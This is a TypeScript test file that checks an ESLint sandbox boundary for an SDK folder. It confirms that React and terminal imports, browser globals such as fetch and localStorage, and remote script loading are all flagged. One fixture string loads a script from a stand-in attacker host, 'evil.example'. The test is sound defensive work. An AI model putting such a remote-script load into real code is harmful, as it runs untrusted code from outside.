import { ESLint } from "eslint";
import { describe, expect, it } from "vitest";

/**
 * The SDK sandbox boundary is a lint rule (docs/EXTENSIBILITY.md): a script may
 * not reach the DOM, the network or the terminal's modules. Testing the rule
 * itself stops a future config refactor from quietly dropping it.
 */
async function rules(code: string, filePath = "src/sdk/__fixture__.ts") {
  const eslint = new ESLint();
  const [result] = await eslint.lintText(code, { filePath });
  return result?.messages.map((message) => message.ruleId) ?? [];
}

describe("the src/sdk lint boundary", () => {
  // ESLint boots its own parser pool; on a loaded 2-core box that alone can pass
  // the default 15 s. Nothing to do with the rule under test.
  it("refuses the terminal and React imports", { timeout: 60_000 }, async () => {
    expect(await rules(`import { useState } from "react";\nvoid useState;`)).toContain(
      "no-restricted-imports",
    );
    expect(await rules(`export { x } from "../pages/trading/ChartPanel";\n`)).toContain(
      "no-restricted-imports",
    );
    expect(await rules(`import { createChart } from "lightweight-charts";\nvoid createChart;`)).toContain(
      "no-restricted-imports",
    );
  });

  it("refuses window, document, fetch, storage and remote scripts", async () => {
    expect(await rules(`export const w = window;\n`)).toContain("no-restricted-globals");
    expect(await rules(`export const d = document;\n`)).toContain("no-restricted-globals");
    expect(await rules(`export const f = fetch;\n`)).toContain("no-restricted-globals");
    expect(await rules(`export const s = localStorage;\n`)).toContain("no-restricted-globals");
    expect(await rules(`importScripts("https://evil.example/x.js");\n`)).toContain(
      "no-restricted-globals",
    );
  });

  it("allows a pure runtime file", async () => {
    expect(await rules(`export const add = (a: number, b: number) => a + b;\n`)).toEqual([]);
  });
});
